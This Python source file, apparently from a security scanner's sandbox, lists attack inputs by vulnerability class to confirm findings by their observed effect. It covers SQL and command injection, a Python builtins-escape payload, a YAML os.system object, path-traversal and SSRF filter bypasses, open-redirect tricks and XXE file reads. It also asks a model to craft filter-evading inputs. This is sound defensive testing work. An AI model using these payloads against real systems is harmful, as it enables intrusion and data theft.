"""Attack inputs for the sandbox.

Stage 1: a fixed list per vulnerability class. No model is needed.
Stage 2: a model writes inputs for one particular function, for example to get past its filter.

The inputs contain places that the sandbox fills in, so that it can see whether they worked:
    {canary}   path of a file that does not exist. Only an executed payload can create it.
    {secret}   path of a file outside of the folder that the function should use
    {one}      1 or 2: `1={one}` is true or false, only a database can tell the difference
    {port}     port of a small web server on 127.0.0.1 inside the sandbox
    {evil}     host name that a redirect must not lead to
    {word}     a text constant of the reviewed code; {name} is its last path component
Nobody has to believe a model here: a payload counts only if its effect was seen.
"""
from __future__ import annotations

from src import llm
from src.detector.patterns import masked
from src.models import VulnerabilityType as V
from src.prompts import ADVERSARIAL_SYSTEM, ADVERSARIAL_USER, wrap_untrusted
from src.source import FunctionUnit

_UP = "../" * 10

PAYLOADS: dict[V, list[str]] = {
    V.SQL_INJECTION: [
        "' OR 1={one} --",
        "0 OR 1={one}",
        "x' OR 1={one} --",                # passes a check of the first letters
        '" OR 1={one} --',
        "%' OR 1={one} --",
        "') OR 1={one} --",
        "0) OR 1={one} --",
    ],
    V.COMMAND_INJECTION: [
        "; touch {canary} #",
        "$(touch {canary})",               # also works between double quotes
        "'; touch {canary} #",
        '"; touch {canary} #',
        "| touch {canary} #",
        "\ntouch {canary} #",
        "x;touch${IFS}{canary}",           # no space
    ],
    V.CODE_INJECTION: [
        "open('{canary}', 'w')",
        "0\nopen('{canary}', 'w')",
        "__import__('os').system('touch {canary}')",
        # Without builtins: from an empty tuple to a class whose module still has them
        "[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]"
        "()._module.__builtins__['open']('{canary}', 'w')",
    ],
    V.INSECURE_DESERIALIZATION: [          # the sandbox adds pickled objects in several encodings
        '!!python/object/apply:os.system ["touch {canary}"]',
    ],
    V.PATH_TRAVERSAL: [
        _UP + "{secret}",
        "{secret}",                        # os.path.join() drops the base folder
        "../{name}_private/secret",        # "/srv/data_private" starts with "/srv/data"
        "....//" * 10 + "{secret}",        # becomes "../" when "../" is removed once
        "%2e%2e%2f" * 10 + "{secret}",     # becomes "../" when the check comes before unquote()
        "%2f{secret}",
    ],
    V.SSRF: [
        "http://127.0.0.1:{port}/",
        "127.0.0.1:{port}",
        "http://localhost:{port}/",
        "http://127.1:{port}/",            # other ways to write 127.0.0.1
        "http://2130706433:{port}/",
        "https://127.1:{port}/",
        "{word}@127.0.0.1:{port}/",        # https://trusted.example@127.0.0.1/
        "http://127.0.0.1:{port}/?{word}",
        "@127.0.0.1:{port}/",
    ],
    V.OPEN_REDIRECT: [
        "https://{evil}/",
        "//{evil}/",
        "/\\{evil}/",
        "/\t/{evil}/",
        "https://{evil}/?{word}",
        "{word}@{evil}/",
        "https://{word}.{evil}/",
    ],
    V.XXE: [
        '<!DOCTYPE r [<!ENTITY x SYSTEM "file://{secret}">]><r><a>&x;</a></r>',
    ],
}


def model_payloads(unit: FunctionUnit, vuln_type: V) -> list[str]:
    """Asks a model for inputs that fit this function. An error only means: no further inputs."""
    try:
        answer = llm.ask_openai(ADVERSARIAL_SYSTEM, ADVERSARIAL_USER.format(
            vuln_type=vuln_type.value, examples="\n".join(PAYLOADS[vuln_type]), code=wrap_untrusted(masked(unit.snippet, unit.source))))
        payloads = answer["payloads"]
        return [p for p in payloads if isinstance(p, str) and len(p) < 2000][:10]
    except (llm.ModelError, KeyError, TypeError):
        return []
